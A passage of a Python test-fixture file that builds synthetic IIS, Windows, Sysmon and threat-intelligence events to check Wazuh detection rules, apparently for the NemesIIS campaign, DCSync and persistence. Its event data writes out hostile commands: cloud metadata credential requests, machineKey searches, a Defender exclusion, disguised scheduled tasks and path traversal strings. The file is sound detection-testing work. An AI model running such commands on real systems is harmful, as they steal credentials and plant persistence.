    return proc(image, cmdline, parent=W3WP, parent_cmd=W3WP_CMD, ofn=ofn, user=user, parentProcessGuid=guid(worker))


def objaccess(process, obj):
    """Security 4663 (File System auditing) for an application pool identity."""
    return winevt(AUDIT_CHANNEL, 4663, 12800, {
        "subjectUserSid": "S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415",
        "subjectUserName": "DefaultAppPool", "subjectDomainName": "IIS APPPOOL", "subjectLogonId": "0x1f2a3b",
        "objectServer": "Security", "objectType": "File", "objectName": obj, "handleId": "0x1234",
        "accessList": "%%4416", "accessMask": "0x1", "processId": "0x1004", "processName": process,
        "resourceAttributes": "S:AI"}, computer="web01.contoso.local")


def aspnet(eid, code, text, path, level="3"):
    """An ASP.NET web event in the Application log. The rules read its rendered message."""
    message = ("Event code: %s \r\nEvent message: %s \r\nEvent time: 12/9/2026 9:12:40 AM \r\n\r\n"
               "Process information: \r\n    Process ID: 4100 \r\n    Process name: w3wp.exe \r\n"
               "    Account name: IIS APPPOOL\\DefaultAppPool \r\n\r\nRequest information: \r\n"
               "    Request URL: https://web01.contoso.local:443%s \r\n    Request path: %s \r\n"
               "    User host address: 203.0.113.50 \r\n" % (code, text, path, path))
    return with_message(winevt(dict(ASPNET, level=level), eid, 3, {"data": code}, computer="web01.contoso.local"),
                        message)


def viewstate_failure():
    return aspnet(1316, "4009", "Viewstate verification failed. Reason: Viewstate was invalid.", "/Login.aspx", level="4")


def nemesiis_iis():
    return [
        ("NemesIIS request answered 404", iis(NEMESIIS_PATH, 404), "204000", 12),
        ("NemesIIS request answered 200", iis(NEMESIIS_PATH, 200), "204001", 14),
        ("NemesIIS request answered 500", iis(NEMESIIS_PATH, 500), "204001", 14),
        ("request for ASP.NETWebAdminFiles in the Framework folder", iis(FRAMEWORK_PATH, 404), "204000", 12),
        ("triple-dot traversal to another file", iis("/..." * 4 + "/Windows/System32/inetsrv/config/applicationHost.config", 404), "204002", 12),
        ("encoded triple-dot traversal", iis("/%2e%2e%2e" * 3 + "/Windows/win.ini", 404), "204002", 12),
        ("near miss: an ordinary page", iis("/Default.aspx", 200), "not 2040", None),
        ("near miss: WinSxS in a search query", iis("/search.aspx", 200, query="q=winsxs+cleanup"), "not 2040", None),
        ("control: two-dot traversal stays on the stock rule", iis("/scripts/../../Windows/win.ini", 404), "31104", 6),
    ]


def nemesiis_host():
    tdgate = r"C:\ProgramData\netsvc\nm-helper.exe"
    startup = r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
    edge = r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe"
    return [
        ("IIS worker starts whoami", w3wp_child(WHOAMI, "whoami", "whoami.exe"), "204012", 13),
        ("IIS worker starts cmd", w3wp_child(CMD, r"cmd.exe /c dir C:\inetpub\wwwroot", "Cmd.Exe"), "204013", 12),
        ("near miss: IIS worker compiles a C# page", w3wp_child(FRAMEWORK + r"\csc.exe", CSC_CMD, "csc.exe"), "not 2040", None),
        ("control: WSUS pool's whoami stays on 203017", proc(WHOAMI, "whoami", parent=W3WP, parent_cmd=r'c:\windows\system32\inetsrv\w3wp.exe -ap "WsusPool" -v "v4.0"', ofn="whoami.exe"), "203017", 14),
        ("application pool's shell runs whoami", proc(WHOAMI, "whoami /all", parent=CMD, parent_cmd="cmd.exe /c whoami /all", user=POOL_USER, ofn="whoami.exe"), "204014", 13),
        ("near miss: a user runs whoami", proc(WHOAMI, "whoami", parent=CMD, ofn="whoami.exe"), "not 2040", None),
        ("application pool asks Azure IMDS for a token", proc(PS, "powershell -c Invoke-RestMethod -Headers @{Metadata='true'} 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'", parent=CMD, user=POOL_USER, ofn="PowerShell.EXE"), "204015", 14),
        ("IIS worker's curl asks AWS IMDS for credentials", w3wp_child(CURL, "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/", "curl.exe", user=WEB_USER), "204016", 14),
        ("IIS worker's cmd searches configs for machineKey", w3wp_child(CMD, r'cmd.exe /c findstr /s /i "machineKey" C:\inetpub\wwwroot\*.config', "Cmd.Exe", user=WEB_USER), "204017", 14),
        ("application pool reads AutoGenKeys with reg.exe", proc(REG, r'reg query "HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys"', parent=CMD, user=POOL_USER, ofn="reg.exe"), "204018", 14),
        ("administrator decrypts the machineKey section", proc(FRAMEWORK + r"\aspnet_regiis.exe", r'aspnet_regiis.exe -pdf "system.web/machineKey" C:\inetpub\wwwroot', parent=CMD, ofn="aspnet_regiis.exe"), "204019", 12),
        ("winsvc.exe started by a task", proc(r"C:\ProgramData\winsvc.exe", r"C:\ProgramData\winsvc.exe", parent=SVCHOST, parent_cmd=SCHEDULE), "204020", 14),
        ("miner started as svchost.exe in Windows\\Temp", proc(r"C:\Windows\Temp\svchost.exe", r"C:\Windows\Temp\svchost.exe --bypass", parent=CMD, user=POOL_USER), "204020", 14),
        ("Defender exclusion for the netsvc folder", proc(PS, r"powershell -c Add-MpPreference -ExclusionPath C:\ProgramData\netsvc", parent=CMD, ofn="PowerShell.EXE"), "204020", 14),
        ("schtasks creates WinWatchdog for winsvc.exe", proc(SCHTASKS, r"schtasks /create /tn WinWatchdog /tr C:\ProgramData\winsvc.exe /sc minute /mo 5 /ru SYSTEM /f", parent=CMD, ofn="schtasks.exe"), "204021", 14),
        ("schtasks creates a fake Edge update task", proc(SCHTASKS, r'schtasks /create /tn MicrosoftEdgeUpdateTask3f9c /tr "cmd /c start /min C:\Users\Public\x.cmd" /sc onlogon /f', parent=CMD, ofn="schtasks.exe"), "204021", 14),
        ("near miss: Edge's own update task", proc(SCHTASKS, r'schtasks /create /tn MicrosoftEdgeUpdateTaskMachineCore /tr "\"%s\" /c" /sc daily /f' % edge, parent=CMD, ofn="schtasks.exe"), "not 2040", None),
        ("_vti_ web shell in aspnet_client", filecreate(W3WP, r"C:\inetpub\wwwroot\aspnet_client\system_web\_vti_3fa2c1.aspx"), "204030", 14),
        ("w<8 hex>.aspx in the web root", filecreate(W3WP, r"C:\inetpub\wwwroot\w5e8a01bc.aspx"), "204030", 14),
        ("IIS worker writes a page", filecreate(W3WP, r"C:\inetpub\wwwroot\App_Start\help.aspx"), "204031", 12),
        ("near miss: IIS worker writes a compile command file", filecreate(W3WP, FRAMEWORK + r"\Temporary ASP.NET Files\root\5e0c1a2b\7d3f4e5a\vqhm2xkd.cmdline"), "not 2040", None),
        ("near miss: IIS worker writes its log", filecreate(W3WP, r"C:\inetpub\wwwroot\App_Data\logs\app.log"), "not 2040", None),
        ("cmd writes a page into the web root", filecreate(CMD, r"C:\inetpub\wwwroot\upload.aspx"), "204032", 12),
        ("IIS worker drops a program into Windows\\Temp", filecreate(W3WP, r"C:\Windows\Temp\svc.exe"), "204033", 12),
        ("winsvc.exe written to ProgramData", filecreate(PS, r"C:\ProgramData\winsvc.exe"), "204034", 14),
        ("MicrosoftEdgeUpdate.cmd in a Startup folder", filecreate(CMD, startup + r"\MicrosoftEdgeUpdate.cmd"), "204034", 14),
        ("TDGate pool lookup", dnsq(tdgate, "td-pool-01.f1push-eino.workers.dev"), "204040", 14),
        ("IIS worker opens the WinSxS administration page (4663)", objaccess(W3WP, r"C:\Windows" + WINSXS_PAGE.replace("/Windows", "").replace("/", "\\")), "204050", 13),
        ("near miss: IIS worker opens its own page (4663)", objaccess(W3WP, r"C:\inetpub\wwwroot\default.aspx"), "not 2040", None),
        ("task runs winsvc.exe (4698)", task_created(r"\WinUpdate", exec_action(r"C:\ProgramData\winsvc.exe")), "204051", 14),
        ("fake Edge update task (4698)", task_created(r"\MicrosoftEdgeUpdateTask3f9c", exec_action(CMD, r"/c start /min C:\Users\Public\x.cmd")), "204052", 14),
        ("near miss: Edge's own update task (4698)", task_created(r"\MicrosoftEdgeUpdateTaskMachineCore{0B2C3F2E-1A2B-4C5D-8E9F-0A1B2C3D4E5F}", exec_action(edge, "/c")), "not 2040", None),
        ("ASP.NET 1309 for a NemesIIS request", aspnet(1309, "3005", "An unhandled exception has occurred.", NEMESIIS_PATH), "204055", 12),
        ("near miss: ASP.NET 1309 for a missing page", aspnet(1309, "3005", "An unhandled exception has occurred.", "/old/page.aspx"), "not 2040", None),
        ("ASP.NET ViewState verification failed", viewstate_failure(), "204056", 10),
    ]


def nemesiis_sequence():
    """Order matters here: 204011 needs the compile before the shell, and 204057 counts 204056. after() makes sure
    analysisd has matched the earlier events before it sees the one that looks back at them."""
    vbc = FRAMEWORK + r"\vbc.exe"
    burst = [("ViewState failure %d of 5" % i, viewstate_failure(), "204056", 10) for i in range(1, 5)]
    return [
        ("IIS worker compiles VB.NET code", w3wp_child(vbc, VBC_CMD, "vbc.exe", worker=700001), "204010", 10),
        ("the same worker then starts cmd", after(w3wp_child(CMD, "cmd.exe /c whoami", "Cmd.Exe", worker=700001)), "204011", 14),
        ("near miss: another worker starts cmd", w3wp_child(CMD, r"cmd.exe /c dir C:\inetpub", "Cmd.Exe", worker=700002), "204013", 12),
    ] + burst + [
        ("ViewState failure 5 of 5", after(viewstate_failure()), "204057", 12),
    ]


# ---------------------------------------------------------------------------------------------------
# Windows Sigma Rules (300001-300007)
# ---------------------------------------------------------------------------------------------------

DOMAIN_CLASS = "19195a5b-6da0-11d0-afd3-00c04fd930c9"   # domainDNS: the domain object
USER_CLASS = "bf967aba-0de6-11d0-a285-00aa003049e2"
# The published sample of Microsoft-Windows-Audit-CVE event 1 (CveEventWrite) is a Warning. 300007 also takes the
# event as Information or Error.
AUDIT_CVE = {"providerName": "Microsoft-Windows-Audit-CVE", "providerGuid": "{85a62a0d-7e17-485f-9d4f-749a287193a6}",
             "version": "0", "level": "3", "opcode": "0", "keywords": "0x8000000000000000", "channel": "Application"}
OTHER_APP = {"providerName": "Contoso Agent", "providerGuid": "{00000000-0000-0000-0000-000000000000}", "version": "0",
             "level": "3", "opcode": "0", "keywords": "0x80000000000000", "channel": "Application"}
CONTOSO_AGENT = r"C:\Program Files\Contoso\agent.exe"
CVE_DATA = {"cVEID": "[CVE-2020-0601] cert validation", "additionalDetails": "CA: Contoso Root"}


def ds_change(descriptor):
    """5136: the domain object's security descriptor set to descriptor (SDDL)."""
    return winevt(AUDIT_CHANNEL, 5136, 14081, {
        "opCorrelationID": "{0b7e1a2c-0000-4000-8000-000000000001}", "appCorrelationID": "-",
        "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": "mallory", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x5a1c2", "dSName": "contoso.local", "dSType": "%%14676", "objectDN": "DC=contoso,DC=local",
        "objectGUID": "{6b2d4c1e-1f1a-4c3e-9d2b-1a2b3c4d5e6f}", "objectClass": "domainDNS",
        "attributeLDAPDisplayName": "nTSecurityDescriptor", "attributeSyntaxOID": "2.5.5.15",
        "attributeValue": descriptor, "operationType": "%%14674"}, computer="dc01.contoso.local")


def ds_access(object_class, mask, access):
    """4662: an access to a directory object of this class. access is the right's message reference (%%1539 WRITE_DAC)."""
    return winevt(AUDIT_CHANNEL, 4662, 14080, {
        "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": "mallory", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x5a1c2", "objectServer": "DS", "objectType": "%{" + object_class + "}",
        "objectName": "%{6b2d4c1e-1f1a-4c3e-9d2b-1a2b3c4d5e6f}", "operationType": "Object Access", "handleId": "0x0",
        "accessList": access + "\r\n\t\t\t\t", "accessMask": mask, "properties": access + "\r\n\t\t{" + object_class + "}",
        "additionalInfo": "-", "additionalInfo2": ""}, computer="dc01.contoso.local")


def windows_sigma():
    dcsync_right = "O:DAG:DAD:AI(OA;;CR;1131f6aa-9c07-11d1-f79f-00c04fc2dcd2;;S-1-5-21-1-2-3-1120)(A;;RPWP;;;S-1-5-21-1-2-3-512)"
    return [
        ("5136 replication right granted on the domain object", ds_change(dcsync_right), "300001", 15),
        ("near miss: 5136 domain ACL change without replication rights",
         ds_change("O:DAG:DAD:AI(A;;RPWP;;;S-1-5-21-1-2-3-1120)"), "60229", 4),
        ("4662 WRITE_DAC on the domain object", ds_access(DOMAIN_CLASS, "0x40000", "%%1539"), "300002", 15),
        ("near miss: 4662 WRITE_DAC on a user object", ds_access(USER_CLASS, "0x40000", "%%1539"), "none", None),
        ("near miss: 4662 READ_CONTROL on the domain object", ds_access(DOMAIN_CLASS, "0x20000", "%%1538"), "none", None),
        ("4662 replication by a user account", dsaccess("alice"), "300003", 15),
        ("near miss: 4662 replication by a computer account", dsaccess("DC03$"), "none", None),
        ("near miss: 4662 replication by Entra Connect (202105)", dsaccess("MSOL_9f8e7d6c5b4a"), "202105", 3),
        (r"4698 task \UpdatMachine", task_created(r"\UpdatMachine", exec_action(CONTOSO_AGENT)), "300004", 15),
        (r"4698 task \SC Scheduled Scan", task_created(r"\SC Scheduled Scan", exec_action(CONTOSO_AGENT)), "300004", 15),
        (r"4698 task \updatmachine (any case)", task_created(r"\updatmachine", exec_action(CONTOSO_AGENT)), "300004", 15),
        (r"near miss: 4698 task \UpdatMachines", task_created(r"\UpdatMachines", exec_action(CONTOSO_AGENT)), "60228", 4),
        ("7045 service UpdatMachine", service("UpdatMachine", CONTOSO_AGENT), "300005", 15),
        ("7045 service SC Scheduled Scan", service("SC Scheduled Scan", CONTOSO_AGENT), "300005", 15),
        ("7045 service WerFaultSvc", service("WerFaultSvc", r"C:\Windows\System32\WerFaultSvc.exe"), "300006", 15),
        ("near miss: 7045 another service (stock 61138)", service("Contoso Agent", CONTOSO_AGENT), "61138", 5),
        ("Audit-CVE event 1 (Warning)", winevt(AUDIT_CVE, 1, 0, CVE_DATA), "300007", 15),
        ("Audit-CVE event 1 written as an Error", winevt(dict(AUDIT_CVE, level="2"), 1, 0, CVE_DATA), "300007", 15),
        ("Audit-CVE event 1 written as Information", winevt(dict(AUDIT_CVE, level="4"), 1, 0, CVE_DATA), "300007", 15),
        ("near miss: another provider's Application warning",
         winevt(OTHER_APP, 1, 0, {"data": "Contoso Agent could not reach its server."}), "none", None),
        ("control: another provider's Application error stays 60602",
         winevt(dict(OTHER_APP, level="2"), 1, 0, {"data": "Contoso Agent stopped."}), "60602", 9),
    ]


# ---------------------------------------------------------------------------------------------------
# OpenCTI (100623-100625): the events OpenCTI/custom-opencti.py writes to analysisd's queue
# ---------------------------------------------------------------------------------------------------

# An agent's alert. custom-opencti.py sends the manager's own alerts from location "opencti", without the agent part.
OPENCTI_AGENT = "[001] (ws01) 10.0.5.21->opencti"
OPENCTI_SHA256 = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"


def opencti_event(body, location=OPENCTI_AGENT):
    return {"kind": "text", "location": location, "event": json.dumps(body)}


def opencti_match(entity_type, observable, labels=2, **fields):
    """custom-opencti.py's event for an observable OpenCTI knows, shaped as OpenCTI 6 and 7 answer its query: labels
    and markings are plain lists."""
    node = {"id": "0e5e40ee-2ad3-4fc3-a9c6-a75869ea3c2e",
            "standard_id": "%s--40ca963a-056c-577b-b5e6-c88c30e7da75" % entity_type.lower(),
            "entity_type": entity_type,
            "parent_types": ["Basic-Object", "Stix-Object", "Stix-Core-Object", "Stix-Cyber-Observable"],
            "spec_version": "2.1", "created_at": "2026-11-02T08:15:01.499Z", "updated_at": "2026-11-02T08:15:04.019Z",
            "createdBy": {"id": "34c3f0f7-3087-45b5-9c6f-7dfb6916c352", "entity_type": "Organization",
                          "identity_class": "organization", "name": "AlienVault", "description": None,
                          "objectLabel": [], "x_opencti_reliability": None},
            "objectMarking": [{"id": "fbfa1fc1-26e8-4058-a699-8db1811dfeed", "entity_type": "Marking-Definition",
                               "definition_type": "TLP", "definition": "TLP:CLEAR", "x_opencti_order": 1,
                               "x_opencti_color": "#ffffff"}],
            "objectLabel": [{"id": "d4323e8a-171e-42b1-a205-%012d" % i, "value": "label %d" % i, "color": "#ff7396"}
                            for i in range(labels)],
            "externalReferences": {"edges": []}, "observable_value": observable, "x_opencti_description": None,
            "x_opencti_score": 80,
            "indicators": {"edges": [{"node": {"id": "766340ed-4d34-48de-b65c-38f668534435",
                                               "pattern": "[%s:value = '%s']" % (entity_type.lower(), observable),
                                               "pattern_type": "stix"}}]},
            "importFiles": {"edges": []}}
    if entity_type != "StixFile":
        node["value"] = observable
    node.update(fields)
    return {"opencti": node, "integration": "opencti"}


def opencti():
    domain = opencti_match("Domain-Name", "zu4f.top")
    sha256 = [{"algorithm": "SHA-256", "hash": OPENCTI_SHA256}]
    return [
        ("OpenCTI knows a domain (Sysmon 22)", opencti_event(domain), "100625", 12),
        ("OpenCTI knows an IPv4 address (Sysmon 3)",
         opencti_event(opencti_match("IPv4-Addr", "203.0.113.77")), "100625", 12),
        ("OpenCTI knows a file by its SHA-256 (Sysmon 1, FIM)",
         opencti_event(opencti_match("StixFile", OPENCTI_SHA256, hashes=sha256, name=None, size=None)), "100625", 12),
        # By default Wazuh decodes at most 256 fields of an event. Older copies of the script also sent every label again
        # as three more fields, and "integration" after them: an observable with about 75 labels raised no alert.
        ("OpenCTI knows a domain with 100 labels",
         opencti_event(opencti_match("Domain-Name", "a.zu4f.top", labels=100)), "100625", 12),
        ("match for the manager's own alert", opencti_event(opencti_match("Domain-Name", "b.zu4f.top"), "opencti"),
         "100625", 12),
        ("match for an agent without an address",
         opencti_event(opencti_match("Domain-Name", "c.zu4f.top"), "[002] (ws02) any->opencti"), "100625", 12),
        ("OpenCTI API unreachable",
         opencti_event({"opencti": {"error": "Connection Error to OpenCTI API"}, "integration": "opencti"}), "100624", 5),
        ("OpenCTI refused the call", opencti_event({"opencti": {
            "error": "OpenCTI API refused the call: AUTH_REQUIRED: You must be logged in to do this."},
            "integration": "opencti"}), "100624", 5),
        ("OpenCTI event with neither a match nor an error",
         opencti_event({"opencti": {"entity_type": "Domain-Name"}, "integration": "opencti"}), "100623", 10),
        ("near miss: an OpenCTI answer without the integration field", opencti_event({"opencti": domain["opencti"]}),
         "none", None),
        ("control: a MISP match stays 100622", opencti_event({"misp": {
            "event_id": "179", "category": "Network activity", "value": "zu4f.top", "type": "domain"},
            "integration": "misp"}, "[001] (ws01) 10.0.5.21->misp"), "100622", 12),
    ]


# ---------------------------------------------------------------------------------------------------
# AbuseIPDB (100651): the events AbuseIPDB/custom-abuseipdb.py writes to analysisd's queue
# ---------------------------------------------------------------------------------------------------

# An agent's alert. custom-abuseipdb.py sends the manager's own alerts, and AbuseIPDB's refusals, from location
# "abuseipdb", without the agent part. tests/test_abuseipdb.py runs the script itself.
ABUSEIPDB_AGENT = "[001] (web01) 10.0.5.21->abuseipdb"


def abuseipdb_event(body, location=ABUSEIPDB_AGENT):
    return {"kind": "text", "location": location, "event": json.dumps(body)}


def abuseipdb_check(srcip, score, reports=52):
    """custom-abuseipdb.py's event for an sshd login failure from SRCIP: what AbuseIPDB knows of it, from REPORTS
    reports (none: AbuseIPDB has no report, and the event says only found 0)."""
    source = {"alert_id": "1765792800.%d" % nxt(), "rule": "5760", "description": "sshd: authentication failed.",
              "full_log": "Dec 15 10:00:00 web01 sshd[4242]: Failed password for root from %s port 52144 ssh2" % srcip,
              "srcip": srcip}
    found = {"found": 1 if reports else 0, "source": source}
    if reports:
        found.update({"abuse_confidence_score": score, "country_code": "NL",
                      "usage_type": "Data Center/Web Hosting/Transit", "isp": "Example Hosting B.V.",
                      "domain": "example.net", "total_reports": reports,
                      "last_reported_at": "2026-12-15T09:58:12+00:00"})
    return {"abuseipdb": found, "integration": "custom-abuseipdb"}


def abuseipdb():
    refused = {"abuseipdb": {"error": 401, "description": "Authentication failed. Your API key is either missing, "
                             "incorrect, or revoked. Note: The APIv2 key differs from the APIv1 key."},
               "integration": "custom-abuseipdb"}
    return [
        ("AbuseIPDB reports the address, confidence 100", abuseipdb_event(abuseipdb_check("203.0.113.10", 100)),
         "100651", 12),
        ("AbuseIPDB reports the address, confidence 1", abuseipdb_event(abuseipdb_check("203.0.113.11", 1)),
         "100651", 12),
        ("reported address in the manager's own alert",
         abuseipdb_event(abuseipdb_check("203.0.113.12", 100), "abuseipdb"), "100651", 12),
        # The script escapes each ":" of the location as "|:", and inject.py does the same.
        ("reported address, from an agent with an IPv6 address",
         abuseipdb_event(abuseipdb_check("203.0.113.13", 100), "[002] (web02) 2001:db8::5->abuseipdb"), "100651", 12),
        ("reported address, from an agent without an address",
         abuseipdb_event(abuseipdb_check("203.0.113.14", 100), "[003] (web03) any->abuseipdb"), "100651", 12),
        # The near misses end on stock 1002 at level 2, below the alert level: "failed" is in the sshd log or the error.
        ("near miss: reported, but at confidence 0", abuseipdb_event(abuseipdb_check("203.0.113.15", 0)),
         "not 100651", None),
        ("near miss: AbuseIPDB has no report of the address",
         abuseipdb_event(abuseipdb_check("203.0.113.16", 0, reports=0)), "not 100651", None),
        ("near miss: AbuseIPDB refused the call", abuseipdb_event(refused, "abuseipdb"), "not 100651", None),
    ]


# ---------------------------------------------------------------------------------------------------
# Sysmon Event 7 exclusions (Exclusion Rules) and the classic Windows PowerShell log (100534, 100550)
# ---------------------------------------------------------------------------------------------------

SEP_BIN = r"C:\Program Files\Symantec\Symantec Endpoint Protection\14.3.9681.7000.105\Bin64"
SEP_DATA = r"C:\ProgramData\Symantec\Symantec Endpoint Protection\14.3.9681.7000.105\Data"
CCSVCHST = SEP_BIN + r"\ccSvcHst.exe"
SYSFER64 = SEP_DATA + r"\Sysfer\x64\sysfer.dll"
SYSFER86 = SEP_DATA + r"\Sysfer\x86\sysfer.dll"
SEP_SIGNER = "Symantec Corporation"
# The SOCFortress Sysmon configuration's tag that 106117 reads; a validly signed DLL then ends on 106120 (level 3).
SIDELOAD = "technique_id=T1073,technique_name=DLL Side-Loading"
SYS32 = r"C:\Windows\System32"
WOW64 = r"C:\Windows\SysWOW64"
X86 = r"C:\Program Files (x86)"
ADOBE_GC = X86 + r"\Common Files\Adobe\AdobeGCClient"
ACROBAT = X86 + r"\Adobe\Acrobat 2017\Acrobat"
NET4 = r"C:\Windows\Microsoft.NET\Framework\v4.0.30319"


def sep_defs(kind, dll):
    return SEP_DATA + "\\Definitions\\%s\\20261201.021\\%s" % (kind, dll)


# Each Sysmon Event 7 exclusion, with the program and the Symantec Endpoint Protection DLL of an event it lowers.
SEP_LOADS = [
    ("900123", CCSVCHST, sep_defs("SDSDefs", "Eraser64.dll")),
    ("900124", CCSVCHST, sep_defs("SDSDefs", "sds_engine_x64.dll")),
    ("900125", CCSVCHST, sep_defs("EDRDefs", "EDRJob.dll")),
    ("900126", CCSVCHST, sep_defs("IPSDefs", "IPSEng64.dll")),
    ("900127", CCSVCHST, sep_defs("BASHDefs", "bbRGen64.dll")),
    ("900128", CCSVCHST, SYSFER64),
    ("900129", CCSVCHST, sep_defs("AsrDefs", "AsrLoader.dll")),
    ("900130", CCSVCHST, sep_defs("PCHDefs", "csdkPCH.dll")),
    ("900131", SYS32 + r"\backgroundTaskHost.exe", SYSFER64),
    ("900132", SYS32 + r"\dllhost.exe", SYSFER64),
    ("900133", SYS32 + r"\conhost.exe", SYSFER64),
    ("900134", SVCHOST, SYSFER64),
    ("900135", r"C:\Program Files\Microsoft OneDrive\25.214.1102.0001\FileCoAuth.exe", SYSFER64),
    ("900136", SYS32 + r"\pacjsworker.exe", SYSFER64),
    ("900137", r"C:\Program Files\ExpressConnect\ExpressConnect.exe", SYSFER64),
    ("900138", SYS32 + r"\RuntimeBroker.exe", SYSFER64),
    ("900139", X86 + r"\Google\GoogleUpdater\143.0.7482.0\updater.exe", SYSFER64),
    ("900140", X86 + r"\Microsoft\Edge\Application\msedge.exe", SYSFER64),
    ("900141", SYS32 + r"\taskhostw.exe", SYSFER64),
    ("900142", SYS32 + r"\wbem\WmiPrvSE.exe", SYSFER64),
    ("900143", CMD, SYSFER64),
    ("900144", PS, SYSFER64),
    ("900145", r"C:\Program Files\cometouspro\chainsaw\chainsaw.exe", SYSFER64),
    ("900169", SYS32 + r"\SearchProtocolHost.exe", SYSFER64),
    ("900171", r"C:\Program Files\Google\Chrome\Application\chrome.exe", SYSFER64),
    ("900172", WOW64 + r"\auditpol.exe", SYSFER86),
    ("900173", ADOBE_GC + r"\AGMService.exe", SYSFER86),
    ("900174", WOW64 + r"\net1.exe", SYSFER86),
    ("900175", WOW64 + r"\net.exe", SYSFER86),
    ("900177", X86 + r"\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", SYSFER86),
    ("900178", WOW64 + r"\WindowsPowerShell\v1.0\powershell.exe", SYSFER86),
    ("900179", ADOBE_GC + r"\AGSService.exe", SYSFER86),
    ("900180", NET4 + r"\mscorsvw.exe", SYSFER86),
    ("900181", ACROBAT + r"\AcroCEF\AcroCEF.exe", SYSFER86),
    ("900182", X86 + r"\Common Files\Adobe\ARM\1.0\AdobeARM.exe", SYSFER86),
    ("900183", ACROBAT + r"\Acrobat.exe", SYSFER86),
    ("900184", NET4 + r"\ngen.exe", SYSFER86),
    ("900185", ADOBE_GC + r"\AdobeGCClient.exe", SYSFER86),
    ("900186", ADOBE_GC + r"\Adobe Genuine Launcher.exe", SYSFER86),
]


def leaf(path):
    return path.rsplit("\\", 1)[-1]


def exclusions_event7():
    """The exclusions hang on every rule of the group sysmon_event7 (Wazuh's if_group), so each lowers the
    SOCFortress Event 7 alert for its program and DLL to level 1, but only when the DLL is validly signed."""
    lowered = [("%s: %s loads %s" % (rid, leaf(image), leaf(loaded)),
                imageload(image, loaded, signature=SEP_SIGNER, rule=SIDELOAD), rid, 1) for rid, image, loaded in SEP_LOADS]
    return lowered + [
        ("svchost loads sysfer.dll, no RuleName: 900134 under 61609", imageload(SVCHOST, SYSFER64, signature=SEP_SIGNER),
         "900134", 1),
        ("WmiPrvSE loads sysfer.dll, Process Injection tag (106104)",
         imageload(SYS32 + r"\wbem\WmiPrvSE.exe", SYSFER64, signature=SEP_SIGNER,
                   rule="technique_id=T1055,technique_name=Process Injection"), "900142", 1),
        ("control: unsigned DLL at sysfer.dll's path stays on 106118",
         imageload(SVCHOST, SYSFER64, signature="-", signed="false", rule=SIDELOAD, status="Unavailable"), "106118", 10),
        ("control: sysfer.dll with an expired signature stays on 106120",
         imageload(SVCHOST, SYSFER64, signature=SEP_SIGNER, rule=SIDELOAD, status="Expired"), "106120", 3),
        ("control: another program loads sysfer.dll, stays on 106120",
         imageload(r"C:\Users\Public\svc.exe", SYSFER64, signature=SEP_SIGNER, rule=SIDELOAD), "106120", 3),
        ("control: svchost loads a sysfer.dll from Public, stays on 106120",
         imageload(SVCHOST, r"C:\Users\Public\sysfer.dll", signature=SEP_SIGNER, rule=SIDELOAD), "106120", 3),
    ]


# The classic Windows PowerShell log: the PowerShell provider (no manifest) writes unnamed Data elements.
WINPS = {"providerName": "PowerShell", "providerGuid": "{00000000-0000-0000-0000-000000000000}", "version": "0",
         "level": "4", "opcode": "0", "keywords": "0x80000000000000", "channel": "Windows PowerShell"}


def engine_state(eid, new, previous):
    """Event 400 when a PowerShell engine starts, 403 when it stops."""
    return winevt(WINPS, eid, 4, {"data": (
        "NewEngineState=%s PreviousEngineState=%s SequenceNumber=13 HostName=ConsoleHost HostVersion=5.1.19041.6456 "
        "HostId=8d2f7a4e-5c1b-4f3e-9a6d-2b7c8e9f0a1b HostApplication=powershell.exe -NoProfile "
        "EngineVersion=5.1.19041.6456 RunspaceId=1c3e5a7b-9d2f-4b6a-8c0e-2f4a6b8d0c1e PipelineId= CommandName= "
        "CommandType= ScriptName= CommandPath= CommandLine=" % (new, previous))})


def windows_powershell():
    return [
        ("PowerShell engine starts (event 400)", engine_state(400, "Available", "None"), "100550", 3),
        ("near miss: engine stops (event 403), ends on 100534", engine_state(403, "Stopped", "Available"), "100534", 1),
    ]


# ---------------------------------------------------------------------------------------------------
# Rules that read a CDB list, installed by the installer's install_lists (100543, 102503, 200120)
# ---------------------------------------------------------------------------------------------------

REMOTE_SERVICES = "technique_id=T1021,technique_name=Remote Services"
UPDATER = r"C:\Program Files\Contoso\Updater\updater.exe"


def audit_path(name, nametype="NORMAL"):
    """An auditd PATH record, which the agent reads from audit.log one record per line."""
    n = nxt()
    return {"kind": "text", "location": "/var/log/audit/audit.log",
            "event": ('type=PATH msg=audit(1764669600.%03d:%d): item=1 name="%s" inode=%d dev=08:01 mode=0100644 '
                      'ouid=0 ogid=0 rdev=00:00 nametype=%s cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0'
                      % (n % 1000, 40000 + n, name, 300000 + n, nametype))}


def linux_netconn(image, dst_ip, dst_port, host="web01"):
    """A Sysmon for Linux network connection (Event 3) as the agent reads it from the system log: XML after the
    program name sysmon, as Sysmon for Linux writes it."""
    n = nxt()
    data = [("RuleName", "-"), ("UtcTime", "2026-12-16 10:00:00.%03d" % (n % 1000)), ("ProcessGuid", guid(n)),
            ("ProcessId", str(4000 + n)), ("Image", image), ("User", "root"), ("Protocol", "tcp"), ("Initiated", "true"),
            ("SourceIsIpv6", "false"), ("SourceIp", "10.0.7.21"), ("SourceHostname", "-"), ("SourcePort", str(40000 + n)),
            ("SourcePortName", "-"), ("DestinationIsIpv6", "false"), ("DestinationIp", dst_ip),
            ("DestinationHostname", "-"), ("DestinationPort", dst_port), ("DestinationPortName", "-")]
    system = ('<System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/><EventID>3</EventID>'
              '<Version>5</Version><Level>4</Level><Task>3</Task><Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>'
              '<TimeCreated SystemTime="2026-12-16T10:00:00.%06d000Z"/><EventRecordID>%d</EventRecordID><Correlation/>'
